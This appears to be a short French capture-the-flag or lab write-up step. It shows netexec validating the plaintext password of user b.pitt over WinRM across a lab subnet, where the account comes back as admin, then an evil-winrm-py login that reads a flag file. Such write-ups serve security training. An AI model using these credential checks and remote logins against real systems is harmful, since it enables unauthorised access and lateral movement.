> Prerequisite :
> Trouver les credentials de `b.pitt`

????

```
nxc winrm "10.42.0.0/24" -u b.pitt -p 'coffeenowJH16!!'
  > SIRIUS [+] HOUNDLABS.EPI\b.pitt:coffeenowJH16!! (admin)
```

✅ En se connectant à l'utilisateur `b.pitt` sur la même machine, on trouve un flag de la même manière :
```
evil-winrm-py --ip 10.42.0.157 -u b.pitt -p 'coffeenowJH16!!'
type /Users/b.pitt/Desktop/flag7.txt
```
